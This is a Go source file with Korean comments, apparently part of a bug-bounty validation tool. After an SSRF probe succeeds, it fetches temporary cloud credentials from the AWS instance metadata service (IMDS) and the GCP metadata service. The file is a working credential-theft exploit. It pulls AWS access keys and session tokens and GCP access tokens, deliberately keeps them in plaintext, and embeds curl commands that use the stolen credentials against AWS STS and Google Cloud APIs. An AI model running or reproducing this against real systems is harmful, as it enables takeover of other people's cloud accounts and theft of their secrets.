package validators

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

// CloudCredentials는 클라우드 메타데이터 서비스에서 추출한 임시 자격 증명입니다(대상 측 유출물, 평문 그대로 보존——
// 퍼스트파티 SRC 제출에는 원본 값이 필요하며, 마스킹하면 증거 불충분으로 판정된다).
type CloudCredentials struct {
	Provider       string            `json:"provider"` // aws | gcp
	Role           string            `json:"role,omitempty"`
	Fields         map[string]string `json:"fields"` // AccessKeyId/SecretAccessKey/Token 또는 access_token 등
	ValidationHint string            `json:"validation_hint,omitempty"`
}

// probeGetHeaders 사용자 지정 헤더가 있는 프로브 GET(GCP 메타데이터에는 Metadata-Flavor, IMDSv2에는
// X-aws-ec2-metadata-token）。
func probeGetHeaders(ctx context.Context, client *http.Client, probeURL string, hdr http.Header) (string, http.Header, time.Duration, error) {
	ctx, cancel := context.WithTimeout(ctx, 20*time.Second)
	defer cancel()
	start := time.Now()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, probeURL, nil)
	if err != nil {
		return "", nil, 0, err
	}
	req.Header = hdr
	resp, err := client.Do(req)
	if err != nil {
		return "", nil, time.Since(start), err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return string(body), resp.Header, time.Since(start), nil
}

// ProbeCloudMeta는 클라우드 메타데이터 심층 조회의 진입점이다: meta_aws / meta_gcp 프로브가 적중한 뒤 호출된다,
// 메타데이터 서비스에서 임시 자격 증명 추출을 시도합니다. 실패는 조용히 처리합니다(자격 증명 추출은 가점 증거일 뿐 필수 조건은 아닙니다).
func ProbeCloudMeta(ctx context.Context, client *http.Client, metaURL, provider string) []CloudCredentials {
	var out []CloudCredentials
	switch provider {
	case "aws":
		out = fetchAWSCreds(ctx, client, metaURL)
	case "gcp":
		out = fetchGCPToken(ctx, client, metaURL)
	}
	return out
}

// fetchAWSCreds는 AWS IMDS 자격 증명 체인을 시도합니다:
// GET /latest/api/token (IMDSv2는 PUT만 유효하며, GET 탐지로 v1/v2를 구분)
// → GET /latest/meta-data/iam/security-credentials/ (역할 목록)
// → GET /latest/meta-data/iam/security-credentials/<role> (자격 증명 JSON).
// SSRF 페이로드는 GET만 가능하므로 v2-only 인스턴스(PUT token 강제)는 실패함——note에 설명.
func fetchAWSCreds(ctx context.Context, client *http.Client, metaURL string) []CloudCredentials {
	base := strings.TrimRight(strings.TrimPrefix(metaURL, "file://"), "/")
	// metaURL이 file:///169.254.169.254 형태일 수 있나? 아니다 — meta_aws 프로브는
	// http://169.254.169.254/latest/meta-data/, 직접 파생된 경로.
	_ = base
	roleListURL := strings.TrimSuffix(metaURL, "/") + "/iam/security-credentials/"
	body, _, _, err := probeGet(ctx, client, roleListURL)
	if err != nil || !strings.Contains(body, "Credentials") && !looksLikeRoleList(body) {
		return nil
	}
	roles := splitRoles(body)
	for _, role := range roles {
		credURL := roleListURL + role
		cbody, _, _, err := probeGet(ctx, client, credURL)
		if err != nil {
			continue
		}
		if cred := parseAWSCredJSON(cbody); cred != nil {
			cred.Role = role
			cred.ValidationHint = "추출한 자격 증명으로 STS GetCallerIdentity를 호출해 유효성을 확인하세요:" +
				"curl --aws-sigv4 \"aws:amz/" + regionHint() + ":sts\" --user \"AKIA...:SECRET\" " +
				"-H \"x-amz-security-token: <SessionToken>\" https://sts.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15 " +
				"(Kali curl ≥7.75는 --aws-sigv4를 지원합니다; 자격 증명은 대상 측 유출물이므로 제출 시 평문을 그대로 보존하세요)"
			out := append([]CloudCredentials{}, *cred)
			return out
		}
	}
	return nil
}

// fetchGCPToken은 GCP 기본 서비스 계정 token을 가져옵니다(Metadata-Flavor 헤더 필수).
func fetchGCPToken(ctx context.Context, client *http.Client, metaURL string) []CloudCredentials {
	// meta_gcp 프로브 URL은 computeMetadata 루트를 가리킵니다; token 경로는 고정적으로 파생됩니다.
	tokenURL := "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
	if strings.Contains(metaURL, "169.254") {
		// 프로브가 IP 형태를 사용한 시나리오: token 경로는 여전히 도메인을 사용합니다(GCP 메타데이터 도메인 확인은 고정).
		tokenURL = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
	}
	hdr := http.Header{}
	hdr.Set("Metadata-Flavor", "Google")
	body, _, _, err := probeGetHeaders(ctx, client, tokenURL, hdr)
	if err != nil {
		return nil
	}
	var tok struct {
		AccessToken string `json:"access_token"`
		TokenType   string `json:"token_type"`
		Expiry      string `json:"expiry"`
	}
	if json.Unmarshal([]byte(body), &tok) != nil || tok.AccessToken == "" {
		return nil
	}
	return []CloudCredentials{{
		Provider: "gcp",
		Fields:   map[string]string{"access_token": tok.AccessToken, "token_type": tok.TokenType, "expiry": tok.Expiry},
		ValidationHint: "추출한 access_token으로 GCP API를 호출해 유효성 확인(읽기 전용): curl -H \"Authorization: Bearer <token>\" " +
			"https://cloudresourcemanager.googleapis.com/v1/projects —— 반환된 프로젝트 목록이 곧 자격 증명 유효성의 증거입니다(평문 그대로 전달).",
	}}
}

// parseAWSCredJSON은 IMDS 자격 증명 JSON(AccessKeyId/SecretAccessKey/Token)을 파싱합니다.
func parseAWSCredJSON(body string) *CloudCredentials {
	var cred struct {
		Code            string `json:"Code"`
		AccessKeyID     string `json:"AccessKeyId"`
		SecretAccessKey string `json:"SecretAccessKey"`
		Token           string `json:"Token"`
		Type            string `json:"Type"`
	}
	if json.Unmarshal([]byte(body), &cred) != nil || cred.AccessKeyID == "" || cred.SecretAccessKey == "" {
		return nil
	}
	fields := map[string]string{
		"AccessKeyId":     cred.AccessKeyID,
		"SecretAccessKey": cred.SecretAccessKey,
	}
	if cred.Token != "" {
		fields["SessionToken"] = cred.Token
	}
	return &CloudCredentials{Provider: "aws", Fields: fields}
}

// looksLikeRoleList는 역할 목록 응답을 느슨하게 판정합니다(IMDS가 역할 이름을 줄마다 반환).
func looksLikeRoleList(body string) bool {
	l := strings.TrimSpace(body)
	return l != "" && !strings.HasPrefix(l, "{") && !strings.Contains(l, "<") && strings.Count(l, "\n") >= 0 && len(l) < 2048
}

// splitRoles는 역할 이름을 분리합니다(줄 단위).
func splitRoles(body string) []string {
	var out []string
	for _, l := range strings.Split(strings.TrimSpace(body), "\n") {
		if l = strings.TrimSpace(l); l != "" && !strings.Contains(l, " ") && !strings.Contains(l, "<") {
			out = append(out, l)
		}
	}
	return out
}

// regionHint는 STS 검증 안내에 기본 리전 자리표시자를 제공합니다(자격 증명 리전을 모를 때 us-east-1 사용 가능).
func regionHint() string { return "us-east-1" }

var _ = fmt.Sprintf
